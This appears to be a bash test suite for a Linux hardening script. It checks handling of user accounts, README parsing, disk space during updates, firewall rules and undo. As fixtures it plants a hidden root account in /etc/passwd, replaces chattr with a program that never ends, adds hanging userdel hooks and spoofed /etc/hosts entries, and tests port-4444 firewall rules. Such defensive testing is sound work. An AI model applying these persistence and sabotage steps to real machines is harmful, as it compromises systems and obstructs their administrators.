  run 'Take these lines|Let only its owner|out of the web folder|Remove /usr/local/bin' --apply --only apps,backdoors
  check "a container is not privileged any more" grep -q '^    privileged: false' /opt/bots/docker-compose.yml; check "...and does not get docker.sock" grep -qE '# DISABLED-BY-CCP: - /var/run/docker.sock' /opt/bots/docker-compose.yml
  check "...but keeps its other folders and rules" sh -c 'grep -q "^      - ./data:/data" /opt/bots/docker-compose.yml && grep -q "^      - ALL" /opt/bots/docker-compose.yml'
  check "a harmless compose file stays as it is" cmp -s /opt/shop/compose.yaml /root/shop.yaml
  check "others cannot read the secrets" test "$(stat -c %a /opt/bots/.env | cut -c3)" = 0
  check "...the web server still reads its own" sh -c 'runuser -u www-data -- cat /var/www/html/.env && ! runuser -u bob -- cat /var/www/html/.env'
  check "...and a service with its own account too" sh -c 'runuser -u apiuser -- cat /opt/api/.env && ! runuser -u bob -- cat /opt/api/.env'
  check "a file without secrets and an example stay" test "$(stat -c %a /opt/shop/.env) $(stat -c %a /opt/shop/.env.example)" = "644 644"
  check "a copy of settings is out of the web folder" no test -e /var/www/html/.site.conf.bak; check "...phpinfo too" no test -e /var/www/html/info.php
  check "...a real page called info.php and an .sql file stay" ls /var/www/html/.x/info.php /var/www/html/install.sql
  check "a program that pip installed stays" test -x /usr/local/bin/tool1; check "...one that was changed afterwards does not" no test -e /usr/local/bin/tool2
  bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null 2>&1; check "--undo: everything is back" sh -c 'grep -q "privileged: true" /opt/bots/docker-compose.yml && test -e /var/www/html/.site.conf.bak && test -e /usr/local/bin/tool2 && [ "$(stat -c "%a %G" /opt/api/.env)" = "644 root" ]'
  ;;
fakes)   # commands that every administrator uses, replaced by a program that never ends
  conf ssh; printf 'rock:x:0:0::/home/rock:/bin/bash\n' >> /etc/passwd; printf 'rock:*:19000:0:99999:7:::\n' >> /etc/shadow; useradd -m mallory
  cp /usr/bin/chattr /root/chattr.real; printf '#!/bin/bash\ntrap "" INT TERM\nwhile :; do echo "you wish"; sleep 1; done\n' > /usr/bin/chattr; chmod 755 /usr/bin/chattr
  printf '#!/bin/bash\necho fake >> /root/fake-ran\nsleep 500\n' > /usr/local/sbin/userdel; cp /usr/local/sbin/userdel /tmp/id; chmod 755 /usr/local/sbin/userdel /tmp/id
  export PATH="/tmp:/usr/local/sbin:$PATH"; hash -r; printf 'Acquire::http::Proxy "http://127.0.0.1:9";\nAcquire::https::Proxy "http://127.0.0.1:9";\n' > /etc/apt/apt.conf.d/zz-offline
  timeout 100 bash -c 'SUDO_USER=alice python3 "$0" "rock|mallory|original" -- bash "$1" --no-color --config /root/t.conf --apply --only users > /tmp/out 2>&1' "$HERE/drive.py" "$S"; rc=$?
  check "a fake chattr does not stop the script" test "$rc" != 124; check "...it is named before the first section" sh -c 'awk "/usr.bin.chattr is not the one/ {f = 1} /=== 1. Users/ {exit !f}" /tmp/out'
  check "...and the work is done" sh -c '! grep -qE "^(rock|mallory):" /etc/passwd'; check "...a fake never wrote its text" no out 'you wish'
  check "a planted userdel in /usr/local/sbin did not run" no test -e /root/fake-ran
  check "without the internet it says what to do" out 'apt-get install --reinstall e2fsprogs'
  timeout 60 bash "$S" --no-color --audit --only users < /dev/null > /tmp/out 2>&1; check "--audit names the fake too" out 'chattr is not the one'
  cp /root/chattr.real /usr/bin/chattr; bash "$S" --no-color --audit --only users < /dev/null > /tmp/out 2>&1; check "with the original there is no message" no out 'Programs that this script itself uses'
  # what Linux itself starts when an account is deleted
  printf '#!/bin/bash\ntrap "" TERM INT\necho ran >> /root/hook-ran\nwhile :; do sleep 1; done\n' > /usr/sbin/user_del; mkdir -p /usr/local/sbin; printf '#!/bin/sh\necho x\n' > /usr/local/sbin/deluser.local; chmod 755 /usr/sbin/user_del /usr/local/sbin/deluser.local; echo 'USERDEL_CMD /usr/sbin/user_del' >> /etc/login.defs; useradd -m eve; useradd -m frank
  timeout 100 python3 "$HERE/drive.py" 'eve|frank|Comment this line|deluser' -- bash "$S" --no-color --config /root/t.conf --apply --only users > /tmp/out 2>&1; rc=$?
  check "a program that runs when an account is deleted is named" out 'USERDEL_CMD'; check "...and did not run" no test -e /root/hook-ran; check "...the accounts are gone" no grep -qE '^(eve|frank):' /etc/passwd; check "...it did not hang" test "$rc" != 124
  check "...the hook of deluser is gone too" no test -e /usr/local/sbin/deluser.local; bash "$S" --undo "$(last_run)" --no-color </dev/null >/dev/null 2>&1; check "--undo: both are back" sh -c 'grep -q "^USERDEL_CMD" /etc/login.defs && test -e /usr/local/sbin/deluser.local'
  # somebody answers no: the deletion must still end
  useradd -m gus; SECONDS=0; timeout 130 python3 "$HERE/drive.py" 'gus' -- bash "$S" --no-color --config /root/t.conf --apply --only users > /tmp/out 2>&1; check "with the hook in place it does not wait forever ($SECONDS s)" test "$SECONDS" -lt 60; check "...the account is gone all the same" no grep -q '^gus:' /etc/passwd; check "...the setting is still there, as answered" grep -q '^USERDEL_CMD' /etc/login.defs; check "...no hook program is left running" no pgrep -f /usr/sbin/user_del
  # Filebeat -> Logstash -> system log -> Filebeat
  load; MODE=apply; mkdir -p /etc/filebeat/modules.d /etc/logstash/conf.d; ask_yes_no() { echo "ASK $1"; return 0; }; restart_or_rollback() { return 0; }
  printf 'filebeat.inputs: []\noutput.elasticsearch:\n  hosts: ["localhost:9200"]\n#output.logstash:\n' > /etc/filebeat/filebeat.yml
  touch /etc/filebeat/modules.d/system.yml; log_loop > /tmp/out; check "no circle of logs without Logstash" test ! -s /tmp/out
  sed -i 's/^#output.logstash/output.logstash/' /etc/filebeat/filebeat.yml; rm /etc/filebeat/modules.d/system.yml; log_loop > /tmp/out; check "...nor when Filebeat does not read the system log" test ! -s /tmp/out
  touch /etc/filebeat/modules.d/system.yml; log_loop > /tmp/out; check "a circle of logs is found" grep -q 'around in a circle' /tmp/out; check "...both are left out" test "$(grep -c '" stop$' /etc/rsyslog.d/00-ccp-logstash.conf)" = 2
  log_loop > /tmp/out; check "...and it asks only once" test ! -s /tmp/out
  ;;
room)    # updates must not fill the disk
  load; MODE=apply; APT_UPDATE_FAILED=0
  # A small computer. Name, download in MB, growth in MB; linux-meta is tiny and pulls in a kernel of 900 MB
  printf 'logstash 360 80\nkibana 296 200\nopenssl 1 0\nfirefox 60 5\nvim 2 1\nlinux-meta 1 930\ngimp 45 10\n' > /tmp/pk
  apt-get() {
    local a n d g sum_d=0 sum_g=0 sim=0 all=0 want=" "
    for a in "$@"; do case "$a" in --assume-no|--print-uris|-s) sim="$a" ;; dist-upgrade) all=1 ;; clean) return 0 ;; -*|install|Dpkg*|DPkg*|Debug*) ;; *) want+="$a " ;; esac; done
    while read -r n d g; do
      grep -qx "$n" /tmp/done && continue
      [[ $all = 1 || "$want" == *" $n "* ]] || continue
      case "$sim" in --print-uris) echo "'http://x/$n' ${n}_1%3a7_amd64.deb ${d}000000 SHA512:x" ;; -s) echo "Inst $n (1)" ;; 0) echo "$n" >> /tmp/done ;; esac
      sum_d=$((sum_d + d)); sum_g=$((sum_g + g))
    done < /tmp/pk
    [[ "$sim" == --assume-no ]] && printf 'Need to get %s MB of archives.\nAfter this operation, %s MB of additional disk space will be used.\n' "$sum_d" "$sum_g"
    [[ "$sim" == 0 ]] || return 0
    read -r -t 0.1 stolen && echo "STOLE $stolen" >> /tmp/apt
    [[ $all = 1 ]] && echo "ALL" >> /tmp/apt || echo "STEP$want" >> /tmp/apt
    echo $(( $(cat /tmp/free) - sum_g )) > /tmp/free; echo $(( $(cat /tmp/free) - sum_d )) >> /tmp/low
    return "${APT_RC:-0}"; }
  dpkg() { echo "dpkg $1" >> /tmp/apt; }; pkg_installed() { [[ "$1" == "${HAVE:-none}" ]]; }
  df() { printf 'F 1M U A C M\n/dev/x %s 0 %s 50%% /\n' "${SIZE:-20000}" "$(cat /tmp/free)"; }
  try_up() { echo "$1" > /tmp/free; echo "$1" > /tmp/low; : > /tmp/apt; : > /tmp/done; upgrade_packages > /tmp/out 2>&1 </dev/null; rc=$?; low="$(sort -n /tmp/low | head -n 1)"; }
  left() { tr ' ' '\n' <<< "$UP_LEFT" | grep . | sort | xargs; }
  check "sizes: 2151 MB" test "$(apt_mb 'Need to get 2151 MB of archives.' 'Need to get')" = 2152; check "...12.3 MB/1,151 MB" test "$(apt_mb 'Need to get 12.3 MB/1,151 MB of archives.' 'Need to get')" = 13
  check "...1.2 GB" test "$(apt_mb 'After this operation, 1.2 GB of additional disk space will be used.' 'After this operation,')" = 1201; check "...freed space does not count" test "$(apt_mb 'After this operation, 900 MB disk space will be freed.' 'After this operation,')" = 0
  try_up 9000; check "enough room: everything at once" test "$(cat /tmp/apt)" = ALL; check "...and nothing is left" test "$rc$UP_LEFT" = 0
  try_up 2600; check "too little room: in steps" no grep -q ALL /tmp/apt; check "...a tiny package that pulls in a kernel is left out" grep -qw linux-meta <<< "$UP_LEFT"
  check "...the others are installed" test "$(sort /tmp/done | xargs)" = "firefox gimp kibana logstash openssl vim"; check "...and it says that something is left" test "$rc" = 2
  try_up 1900; check "less room: the big ones stay out too" test "$(left)" = "kibana linux-meta logstash"; check "...the reserve stays free all the time" test "$low" -ge 1500
  check "...the important ones come first" sh -c 'head -n 1 /tmp/apt | grep -q openssl'; check "...apt does not swallow a list" no grep -q STOLE /tmp/apt
  try_up 900; check "almost full: installs nothing" test ! -s /tmp/done; check "...and says so" test "$rc" = 2
  HAVE=elasticsearch SIZE=60000 try_up 7000; check "Elasticsearch needs a tenth of the disk" no grep -q ALL /tmp/apt; check "...which stays free" test "$low" -ge 6000
  APT_RC=100 try_up 9000; check "apt failed: half installed packages are finished" grep -q 'dpkg --configure' /tmp/apt; check "...and it is reported" test "$rc" = 1
  # snaps
  timeout() { shift; "$@"; }
  snap() { case "$*" in "refresh --list") printf 'Name Version Rev Size Publisher Notes\ngnome 42 200 531MB canonical -\nfirefox 140 5000 260MB mozilla -\nbare 1 5 4kB canonical -\n' ;; refresh*) echo "$2" >> /tmp/snaps; echo $(( $(cat /tmp/free) - 200 )) > /tmp/free ;; "list --all") printf 'firefox 139 4900 x y disabled\n' ;; remove*) echo "$*" >> /tmp/snaps ;; esac; }
  echo 2000 > /tmp/free; : > /tmp/snaps; refresh_snaps > /tmp/out 2>&1; check "the browser is refreshed first" test "$(head -n 1 /tmp/snaps)" = firefox; check "...a snap that is too big is not" no grep -qx gnome /tmp/snaps
  check "...and it is named" grep -q 'room: snap(s).*gnome' /tmp/out; check "...an old version makes room" grep -q 'remove firefox --revision=4900' /tmp/snaps
  ;;
crash)   # a mistake in one section must not stop the others
  conf ssh; useradd -m mallory
  sed 's/^sec_sudoers() {$/&\n  echo "$NO_SUCH_VARIABLE"/' "$S" > /root/broken.sh; check "(plant) one section is broken" no cmp -s "$S" /root/broken.sh
  broken() { python3 "$HERE/drive.py" 'mallory|login.defs|apport|sysctl' -- bash /root/broken.sh --no-color --config /root/t.conf "$@" > /tmp/out 2>&1; }
  broken --apply --only users,sudoers,permissions,kernel
  check "the broken section is named" out "CRITICAL.*Section 'sudo[a-z]*' stopped"; check "the section before it was done" no id mallory
  check "the sections after it run too" out '^=== [0-9]+[.] Kernel'; check "...up to the summary" out 'Undo cmd: sudo bash'
  check "...once each" test "$(grep -c '^=== 1. Users' /tmp/out) $(grep -c '^=== Summary' /tmp/out)" = "1 1"
  check "...with the counts of the whole run" test "$(sed -nE 's/.*FIXED: ([0-9]+).*/\1/p' /tmp/out)" = "$(grep -c '^\[FIXED\]' /tmp/out)"
  check "no state file is left" no ls /root/cp-super/continue-*
  bash /root/broken.sh --undo "$(last_run)" --no-color </dev/null >/dev/null 2>&1; check "--undo knows the whole run" id mallory
  # names of the README's own network in /etc/hosts
  printf '<html><body><p>Webmail runs at http://mail.inside.out and help is on https://www.example.com</p><h2>Critical Services:</h2><ul><li>SSH</li></ul><h2>Authorized Administrators</h2><pre>\nalice (you)\n</pre><h2>Authorized Users</h2><pre>\nbob\n</pre></body></html>' > /home/alice/README.html
  cp /etc/hosts /tmp/h; printf '127.0.0.1 smb.inside.out\n10.9.9.9 shop.inside.out\n127.0.0.1 www.example.com.evil.org\n' >> /etc/hosts
  SUDO_USER=alice timeout 100 bash "$S" --no-color --audit --only backdoors --readme /home/alice/README.html < /dev/null > /tmp/out 2>&1
  check "an address like mail.inside.out does not stop the script" out '^=== Summary'
  check "another name of the same network on this computer is fine" no out 'hosts entry.*smb.inside.out'; check "...but not on a foreign address" out 'hosts entry.*shop.inside.out'
  check "...and not for a public domain" out 'hosts entry.*evil.org'; cat /tmp/h > /etc/hosts ;;
readme-find)   # real practice images: a link "ReadMe.desktop" on the Desktop that opens a local file, old READMEs, PDFs
  D=/home/alice/Desktop; mkdir -p "$D" /opt/aeacus/assets
  link() { printf '[Desktop Entry]\nType=Application\nExec=%s\nName=ReadMe\n' "$1" > "$D/ReadMe.desktop"; }
  lists() { printf '<html><body><h1>Shop README</h1><h2>Critical Services:</h2><ul><li>SSH (openssh-server)</li></ul><h2>Authorized Administrators and Users</h2><pre><b>Authorized Administrators:</b>\nalice (you)\n    password: x\n%s</pre><pre><b>Authorized Users:</b>\nbob\n%s</pre></body></html>' "$1" "$2"; }
  look() { SUDO_USER=alice timeout 60 bash "$S" --no-color --audit --only users < /dev/null > /tmp/out 2>&1; }
  got() { grep -qE "Authorized Admins: +$1\$" /tmp/out && grep -qE "Authorized Users: +$2\$" /tmp/out; }
  lists "" "carol" > /opt/aeacus/assets/ReadMe.html
  link '/usr/bin/firefox /opt/aeacus/assets/ReadMe.html'; look; check "ReadMe.desktop with a program and a local file" got alice 'bob carol'
  link 'xdg-open "file:///opt/aeacus/assets/ReadMe.html"'; look; check "...with file://" got alice 'bob carol'
  mkdir -p "/opt/my shop"; mv /opt/aeacus/assets/ReadMe.html "/opt/my shop/ReadMe.html"; link 'firefox "/opt/my shop/ReadMe.html"'; look; check "...in a folder with a space" got alice 'bob carol'
  mv "/opt/my shop/ReadMe.html" /opt/aeacus/assets/ReadMe.html; rm "$D/ReadMe.desktop"; look; check "no link at all, only the file of the scoring engine" got alice 'bob carol'
  link '/usr/bin/firefox /opt/aeacus/assets/ReadMe.html'
  for f in ReadMe.html readme.txt 'Read Me.html' 'Updated README.html'; do lists "" "dora" > "$D/$f"; look; check "a file on the Desktop comes before the link: $f" got alice 'bob dora'; rm "$D/$f"; done
  echo '<html><body><h1>README</h1><p>This ReadMe is deprecated. Please use the one on your desktop. SSH was used here.</p></body></html>' > "$D/old-readme.html"; look
  check "a README without lists is not the last word" got alice 'bob carol'; check "...and the other one is named" out 'more than one README.*old-readme'
  rm "$D/old-readme.html"; printf '%%PDF-1.4 x' > "$D/README.pdf"
  printf '#!/bin/sh\nprintf "Shop & more\\n Authorized Administrators:\\n   - alice\\n       password: x\\n Authorized Users:\\n   - bob\\n   - erin\\n\\nCritical Services\\n - OpenSSH Server\\n - Caddy\\nCritical Service Passwords\\n\\n Caddy\\n   - root:secret\\n"\n' > /usr/local/bin/pdftotext; chmod +x /usr/local/bin/pdftotext; look
  check "a PDF on the Desktop is read" got alice 'bob erin'; check "...'Critical Service Passwords' is no service" no out 'Critical Services: .*Critical( |$)'
  rm /usr/local/bin/pdftotext; command -v pdftotext >/dev/null || command -v mutool >/dev/null || { look; check "a PDF that cannot be read is named" out 'is a PDF and cannot be read'; }
  rm "$D/README.pdf"; mkdir -p /home/bob/Desktop; lists "" "mallory" > /home/bob/Desktop/README.html; look; check "the README of another user does not come first" got alice 'bob carol'; rm -r /home/bob/Desktop
  # plain text with drawn lines, Markdown, tables of people
  rm -f "$D"/*; plain() { printf '%b' "$1" > "$D/$2"; look; got "$3" "$4"; }
  check "plain text with lines below the headings" plain 'SHOP\n\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\nWe sell bikes.\n\nAUTHORIZED ADMINISTRATORS\n==========\n  alice (Alice Ford) - Owner\n\nAUTHORIZED USERS\n----------\n  bob (Bob Lee) - Support\n\nCRITICAL SERVICES\n\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\nThe following services must remain:\n\n  - SSH (port 22)\n  - Nginx\n\nSCORING\n\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\xe2\x95\x90\nPoints are awarded for:\n  - Removing malware\n  - Hardening services\n' ReadMe.txt alice bob
  check "...the text after the services is no service" grep -qE '^  Critical Services: +SSH Nginx$' /tmp/out; rm "$D/ReadMe.txt"
  check "Markdown" plain '# Shop\n\nText.\n\n## Critical Services\n- **OpenSSH**\n- `nginx`\n\n## Authorized Administrators\n- alice\n\n### Authorized Users\n- bob\n- carol\n\n## Notes\n- nothing\n' README.md alice 'bob carol'
  check "...with its services" grep -qE '^  Critical Services: +OpenSSH nginx$' /tmp/out; rm "$D/README.md"
  printf '<html><body><h2>People</h2><table><tr><th>Administrators</th><th>Name</th><th>Password</th></tr><tr><td>alice</td><td>Alice Ford (you)</td><td>x</td></tr><tr><td>dave</td><td>Dave left the board, he is no longer administrator.</td><td>y</td></tr></table><table><tr><th>Standard users</th><th>Name</th></tr><tr><td>bob</td><td>Bob Lee. Bob used to be an administrator, that is no longer the case.</td></tr><tr><td>carol</td><td>no longer with us</td></tr></table><h2>To do</h2><ul><li>A new standard user <b>saoirse</b> (Saoirse Quill) with the first password <code>Meadow#Lark-55</code>.</li><li>A new group <b>field</b> with exactly these members: bob and saoirse.</li></ul></body></html>' > "$D/README.html"; look
  check "tables of people: 'no longer administrator' is a user, 'no longer with us' is nobody" got alice 'dave bob'
  check "'A new standard user saoirse' is a new account" out 'New accounts in text: +saoirse'; check "...and a new group with its members" out 'Custom Group Adds: +bob:field saoirse:field'
  SUDO_USER=alice python3 "$HERE/drive.py" 'saoirse|README ask' -- bash "$S" --no-color --apply --only users > /tmp/out 2>&1
  check "...it gets the first password of the README" bash -c 'h="$(getent shadow saoirse | cut -d: -f2)"; [[ "$h" == \$* ]] && [[ "$(perl -e "print crypt(q(Meadow#Lark-55), q($h))")" == "$h" ]]'; userdel -r saoirse 2>/dev/null; rm "$D/README.html"
  # one list for everybody, and people who only get a mailbox
  printf '<html><body><h2>Critical Services:</h2><ul><li>SSH</li></ul><h2>Authorized Users</h2><h3>Linux System Users (Red Team):</h3><ul><li>alice:pw1 (you)</li><li>dave (admin)</li><li>bob</li><li>carol</li></ul><h3>Mail-Only Users (create mailboxes only, do NOT add as Linux users):</h3><h4>Blue Team:</h4><ul><li>zed</li><li>yan</li></ul></body></html>' > /opt/aeacus/assets/ReadMe.html; look
  check "'dave (admin)' is an administrator, 'alice:pw (you)' a user" got dave 'alice bob carol'; check "'alice:pw (you)' is no group" out 'Custom Groups: +<none>'; check "people with only a mailbox are not authorized here" no grep -qE 'Authorized (Admins|Users):.*(zed|yan)' /tmp/out
  useradd -m dave; printf '\n' > /root/x; SUDO_USER=alice python3 "$HERE/drive.py" '.' -- bash "$S" --no-color --apply --only users > /tmp/out 2>&1
  check "...and no account is made for them" no id zed; check "the signed-in user keeps the admin rights" bash -c 'id -nG alice | grep -qw sudo' ;;
readme)
  # What the README names as critical services: a missed one would be stopped
  load; is() { [[ "$1" == "$2" ]]; }
  sorted() { tr 'A-Z ' 'a-z\n' <<< "$1" | sort | xargs; }
  t() { # t NAME "expected services" HTML
    AUTHORIZED_ADMINS="" CRITICAL_SERVICES="" README_LOADED=0 README_SVC_NONE=0
    printf '%b' "$3" > /tmp/r.html; parse_readme_file /tmp/r.html >/dev/null 2>&1
    check "README services: $1" is "$(sorted "$CRITICAL_SERVICES")" "$(sorted "$2")"
  }
  w() { check "README services: $1" is "$3" "$2"; }
  H='<h3>Critical Services</h3>'
  t "short list as before" "ssh apache2 mysql" "$H<ul><li>Secure Shell (SSH)</li><li>Apache2 Web Server</li><li>MySQL</li></ul>"
  t "none" "" "$H<ul><li>None</li></ul>"
  t "name, then sentences" "openssh sshd nginx" "$H<ul><li><b>OpenSSH server</b> (sshd, port 22). All authorized administrators log in from home with a password.</li><li>Nginx (port 80): the public page of the shop and all pages below /news/.</li></ul>"
  t "name with a dash" "samba bind" "$H<ul><li>File shares (Samba) - the teachers open the marks from the staff room every morning.</li><li>DNS (BIND) \xe2\x80\x93 answers for the zone school.lan and nothing else at all.</li></ul>"
  t "item over several source lines" "vsftpd" "$H<ul>\n<li>\n vsftpd (port 21). The scanner in the hall\n uploads here, Apache2 was used before,\n it needs an account.</li>\n</ul>"
  t "sentences in items" "apache2 ssh" "$H<ul><li>The web shop runs on Apache2 and has to be reachable for customers all day.</li><li>The administrators connect from home using SSH and their own password.</li></ul>"
  t "a paragraph" "apache mysql ssh" "$H<p>This computer runs Apache and MySQL for the company web site.</p><p>Remote administrators need SSH.</p>"
  t "after a colon in one line" "ssh apache2 mysql" "<p>Critical Services: SSH, Apache2, and MySQL.</p>"
  t "comma inside brackets" "openssh sshd apache" "<p>Critical Services: OpenSSH (sshd, port 22), Apache</p>"
  t "two in one item" "ssh ftp" "$H<ul><li>SSH and FTP</li></ul>"
  t "ends with a full stop" "postgresql" "$H<ul><li>PostgreSQL.</li></ul>"
  t "not disable" "openssh" "$H<ul><li>The OpenSSH service must never be stopped, not even for a short time.</li></ul>"
  t "ssh, not as root" "ssh" "$H<ul><li>All of the administrators sign in here with SSH, not as root.</li></ul>"
  t "forbidden is not critical" "ssh" "$H<ul><li>SSH</li><li>Telnet and FTP are not allowed on any computer of this company.</li></ul>"
  t "ordinary words" "ssh" "$H<ul><li>All employees talk to the server named atlas over SSH and print nothing there.</li></ul>"
  t "text after the list" "openssh vsftpd" "$H OpenSSH Server<br>vsftpd<p>Employees who used the old Apache web site or MySQL must ask the manager first.</p>"
  t "links and paths" "samba" "$H<ul><li>Samba: the share /srv/apache2/files, described on http://help.example.com/nginx in detail for all.</li></ul>"
  t "list in a list" "ssh apache2" "$H<ul><li>SSH<ul><li>SSH from the office</li></ul></li><li>Apache2</li></ul>"
  t "package names" "openssh-server" "$H<ul><li>openssh-server (port 22). Used by the administrators for all of their daily work.</li></ul>"
  t "users untouched" "ssh" "$H<ul><li>SSH</li></ul><h2>Authorized Administrators</h2><pre>\nalice (you)\n</pre>"
  t "paragraphs in items" "openssh apache2" "$H<ul><li><p>OpenSSH</p><p>All of the administrators use it every day.</p></li><li><p>The web shop of the company runs on Apache2 all day.</p></li></ul>"
  t "README as plain text" "openssh samba" "Critical Services:\n* OpenSSH (port 22). The administrators use it from home\n  every day, and from the office.\n- Samba\n\nScenario\nNginx is old.\n"
  README_SVC_ODD=""; t "a name to check" "ssh" "$H<ul><li>SSH</li><li>Jellyfin (port 8096). The films of the club are shown with it every Friday.</li></ul>"
  w "...is shown" 1 "$(grep -c Jellyfin <<< "$README_SVC_ODD")"
  README_SVC_ODD=""; t "a service that is only mentioned" "apache2" "$H<ul><li>Apache2. The shop on it keeps all of the orders in a MySQL database.</li></ul>"
  w "...is shown too" 1 "$(grep -c MySQL <<< "$README_SVC_ODD")"
  README_SVC_ODD=""; t "a service below the list" "ssh" "$H<ul><li>SSH</li></ul><p>Printing (CUPS) is used too. No other network service is needed.</p><h2>Scenario</h2><p>Samba is a dance.</p>"
  w "...is shown, but not what comes after the next heading" "Printing (CUPS) is used too. No other network service is needed." "${README_SVC_ODD%$'\n'}"
  README_SVC_ODD=""; t "same service again" "vsftpd" "$H<ul><li>vsftpd (port 21). The old recorders of the reporters only know plain FTP.</li></ul>"
  w "...needs no message" "" "$README_SVC_ODD"
  t "none" "" "$H<ul><li>None</li></ul>"; w "none is known" 1 "$README_SVC_NONE"; t "no heading" "" "<h2>Authorized Users</h2><pre>bob</pre>"; w "...missing is not none" 0 "$README_SVC_NONE"
  # without python3
  command() { [[ "$2" == python3 ]] && return 1; builtin command "$@"; }
  t "no python: names in front" "openssh sshd nginx samba" "$H<ul><li><b>OpenSSH server</b> (sshd, port 22). All administrators log in.</li><li>Nginx (port 80): the public page of the shop and more.</li><li>File shares (Samba) - the teachers open the marks.</li></ul>"
  t "no python: short" "ssh apache2 mysql" "$H<ul><li>Secure Shell (SSH)</li><li>Apache2 Web Server</li><li>MySQL.</li></ul>"
  t "no python: none" "" "$H<ul><li>None</li></ul>"; w "no python: none is known" 1 "$README_SVC_NONE"
  unset -f command
  # Not known is not the same as none: nothing that can cut off a service may be offered
  printf 'AUTHORIZED_ADMINS="alice"\nAUTHORIZED_USERS="bob"\n' > /root/t.conf
  run . --apply --only firewall; check "unknown services: the firewall is not switched on" no out 'Enforce UFW default deny'
  check "...and the script says why" out 'critical services are not known, so the firewall is not changed'
  check "...and how to give them" out 'No critical services were found.*CRITICAL_SERVICES='
  printf 'CRITICAL_SERVICES="none"\n' >> /root/t.conf
  run NOPE --apply --only firewall; check "'none' in the config file means none" out 'Enforce UFW default deny'
  stops() { ( CRITICAL_SERVICES="$1" README_SVC_NONE="$2" MODE=apply; unit_active() { [[ "$1" =~ ^(ssh|vsftpd|telnet)\. ]]; }; unit_enabled() { false; }; unit_exists() { true; }; pkg_installed() { [[ "$1" == vsftpd ]]; }
    ask_yes_no() { echo "ASK $1"; false; }; sec_services ) </dev/null 2>/dev/null | grep '^ASK' | grep -oE 'ssh\.|telnet|vsftpd' | sort -u | xargs; }
  check "unknown services: only telnet is offered for stopping" is "$(stops "" 0)" "telnet"
  check "no critical services: all are offered" is "$(stops "" 1)" "ssh. telnet vsftpd"
  check "ssh critical: the others are offered" is "$(stops ssh 0)" "telnet vsftpd"
  ;;
unit)
  load; MODE=apply
  a="$BACKUP_DIR" b="$RUN_ID"; echo keep >> "$MANIFEST"; init_workdir; check "a second run in the same second gets its own folder" test "$RUN_ID $BACKUP_DIR" = "$b-2 $a-2"; check "...its list and report too" test "$MANIFEST $REPORT_FILE" = "$a-2/manifest.tsv $WORK_DIR/findings-$b-2.txt"
  check "...the list of the first one stays" grep -qx keep "$a/manifest.tsv"
  echo old > /root/w; backup_file /root/w; echo new > /root/w; (bash "$S" --undo "$b-2" --no-color </dev/null) >/dev/null 2>&1; check "...the second one can be undone" grep -qx old /root/w
  RUN_ID="$b" BACKUP_DIR="$a"; init_workdir; check "...a third one gets the next number" test "$RUN_ID" = "$b-3"
  # With pipefail, "program | grep -q" can say "no" although the text is there: write grep -q TEXT < <(program)
  check "no answer of the script depends on a pipe into grep -q" test "$(grep -vE '^[[:space:]]*#' "$S" | grep -cE '[^|][|][[:space:]]*grep -[a-zA-Z]*q')" = 0
  ufw() { cat /tmp/ufw; }
  printf 'Status: active\n\nTo                         Action      From\n--                         ------      ----\n22/tcp                     ALLOW IN    Anywhere\n8080/tcp                   DENY IN     6.6.6.6\n8080                       ALLOW IN    Anywhere\n80/tcp                     DENY IN     Anywhere\n80,443/tcp (Apache Full)   ALLOW IN    Anywhere\n6000:6010/tcp              ALLOW IN    Anywhere\n25/tcp (v6)                ALLOW IN    Anywhere (v6)\n2049/udp                   ALLOW IN    Anywhere\n40000:40100/tcp            LIMIT IN    Anywhere\n' > /tmp/ufw
  for r in 22/tcp=open 8080/tcp=open 80/tcp=blocked 443/tcp=open 6005/tcp=open 25/tcp= 2049/tcp= 40000:40100/tcp=open; do check "UFW state of ${r%=*} is '${r#*=}'" test "$(ufw_port_state "${r%=*}")" = "${r#*=}"; done
  unset -f ufw
  is() { [[ "$1" == "$2" ]]; }
  check "normalize_list survives an apostrophe" is "$(normalize_list "don't, vim,,nmap"$'\r\n'"john")" "don't vim nmap john"
  check "normalize_list empty" is "$(normalize_list '')" ""
  cat > /tmp/r.html <<'H'
<html><body><h3>Critical Services:</h3><ul><li>Secure Shell (SSH)</li><li>Very Secure FTP Daemon (vsftpd)</li><li>Apache2 Web Server</li><li>MySQL</li></ul>
<h2>Authorized Administrators and Users</h2><pre><b>Authorized Administrators:</b>
alice (you)
	password: abc
<b>Authorized Users:</b>
bob
</pre></body></html>
H
  parse_readme_file /tmp/r.html
  check "README users" is "$AUTHORIZED_ADMINS|$AUTHORIZED_USERS" "alice|bob"
  check "README services" is "$CRITICAL_SERVICES" "SSH vsftpd Apache2 MySQL"
  for s in ssh vsftpd apache2 mysql; do check "$s is protected" is_critical_service $s; done
  for s in nginx proftpd postgresql; do check "$s is not protected by accident" no is_critical_service $s; done
  A="22/tcp 80/tcp 443/tcp"
  for r in 'ufw allow 22/tcp' 'ufw allow 80,443/tcp' 'ufw allow from 10.0.0.0/8 to any port 22 proto tcp' 'ufw allow OpenSSH' "ufw allow 'Apache Full'"; do check "firewall rule expected: $r" ufw_rule_expected "$r" "$A"; done
  for r in 'ufw allow 2222/tcp' 'ufw allow 8080/tcp' 'ufw allow 22,4444/tcp' 'ufw allow 6000:6010/tcp' 'ufw allow from 6.6.6.6' 'ufw allow Samba' 'ufw route allow 4444' "ufw allow 4444 comment 'for port 22'"; do check "firewall rule reported: $r" no ufw_rule_expected "$r" "$A"; done
  cat > /tmp/t.html <<'H'
<h2>Authorized Administrators</h2><table><tr><th>Username</th><th>Password</th></tr><tr><td>jim</td><td>x1!</td></tr><tr><td>pam</td><td>Secret9</td></tr></table>
<h2>Authorized Users</h2><table><tr><td>dwight</td><td>Sales</td></tr></table>
<h3>Critical Services</h3><ul><li>Domain Name Service</li><li>File sharing</li><li>The company needs these:</li></ul>
H
  parse_readme_file /tmp/t.html
  check "README tables" is "$AUTHORIZED_ADMINS|$AUTHORIZED_USERS" "jim pam|dwight"
  printf '<h3>Authorized Administrators</h3>\n<table>\n<tr>\n <th>\n  Name</th>\n <th>Password</th>\n</tr>\n<tr>\n <td><p>jim</p></td>\n <td>hunter2</td>\n</tr>\n</table>\n<h3>Critical Services</h3><ul>\n<li>Domain Name Service</li>\n<li>File sharing</li></ul>' > /tmp/m.html
